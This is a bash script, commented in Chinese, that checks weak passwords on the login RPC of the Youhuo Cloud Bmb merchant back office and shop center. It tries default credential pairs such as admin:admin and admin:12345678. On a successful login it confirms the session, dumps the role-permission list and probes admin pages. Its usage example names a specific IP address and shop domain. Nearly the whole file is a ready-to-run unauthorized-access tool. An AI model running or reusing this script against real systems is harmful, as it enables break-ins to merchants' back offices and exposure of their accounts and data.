#!/usr/bin/env bash
# 优获云 Bmb 系统 com.nyy.Remoting 登录 RPC 弱口令验证（UhuoBmb 商户后台 / KbBmb 店铺中心）
# 用法: bash uhuobmb_kbbmb_weak_password.sh <源站IP或域名> <登录页域名Host>
#   例: bash uhuobmb_kbbmb_weak_password.sh 47.101.41.163 shop.icaipu.cn
set -u

SRC="${1:?need source ip/domain}"
HOSTHDR="${2:?need login vhost, e.g. shop.example.com}"
B="http://${SRC}"
JAR="$(mktemp)"; trap 'rm -f "$JAR"' EXIT

req() { # $1=path $2=body
  curl -s -b "$JAR" -c "$JAR" -X POST "${B}$1" \
    -H "Host: ${HOSTHDR}" \
    -H "Content-Type: application/json;charset=UTF-8" \
    -H "X-Requested-With: XMLHttpRequest" \
    --data-binary "$2"
}

echo "[*] 1) 取会话：GET /UhuoBmb/bmb_login.jsp"
curl -s -o /dev/null -w "    http=%{http_code} size=%{size_download}\n" \
  -c "$JAR" "${B}/UhuoBmb/bmb_login.jsp" -H "Host: ${HOSTHDR}"

for pair in "admin:12345678" "test:123456" "admin:admin" "admin:123456"; do
  u="${pair%%:*}"; p="${pair##*:}"
  echo "[*] 2) UhuoBmb 尝试 ${u}/${p}"
  r=$(req "/UhuoBmb/Manager" "{\"para\":{\"user\":\"${u}\",\"password\":\"${p}\"},\"beanName\":\"BmbLoginManager\",\"method\":\"checkUser\"}")
  echo "    $r"
  if echo "$r" | grep -q '"Status":true'; then
    hit="${u}/${p}"; break
  fi
done
[ -z "${hit:-}" ] && { echo "[-] UhuoBmb 未命中"; }

if [ -n "${hit:-}" ]; then
  echo "[+] 命中 ${hit}，确认认证态："
  curl -s -o /dev/null -w "    main.jsp http=%{http_code} size=%{size_download}\n" \
    -b "$JAR" "${B}/UhuoBmb/main.jsp" -H "Host: ${HOSTHDR}"
  echo "[+] 角色权限清单（MenuManager/getRoleSecurity）："
  req "/UhuoBmb/Manager" '{"para":{},"beanName":"MenuManager","method":"getRoleSecurity"}'
  echo
  for pg in bmb_user_shop.jsp bmb_role_security.jsp; do
    curl -s -o /dev/null -w "    ${pg} http=%{http_code} size=%{size_download}\n" \
      -b "$JAR" "${B}/UhuoBmb/${pg}" -H "Host: ${HOSTHDR}"
  done
fi

echo "[*] 3) KbBmb 店铺中心（注意 beanName 前缀 kb.）"
curl -s -o /dev/null -w "    index.jsp http=%{http_code} size=%{size_download}\n" \
  -c "$JAR" "${B}/KbBmb/index.jsp" -H "Host: ${HOSTHDR}"
for pair in "admin:12345678" "test:123456"; do
  u="${pair%%:*}"; p="${pair##*:}"
  echo "    尝试 ${u}/${p}"
  r=$(req "/KbBmb/Manager" "{\"para\":{\"user\":\"${u}\",\"password\":\"${p}\"},\"beanName\":\"kb.KbBmbLoginManager\",\"method\":\"checkUser\"}")
  echo "    $r"
  if echo "$r" | grep -q '"Status":true'; then
    curl -s -o /dev/null -w "    kb_main_board.jsp http=%{http_code} size=%{size_download}\n" \
      -b "$JAR" "${B}/KbBmb/kb_main_board.jsp" -H "Host: ${HOSTHDR}"
    break
  fi
done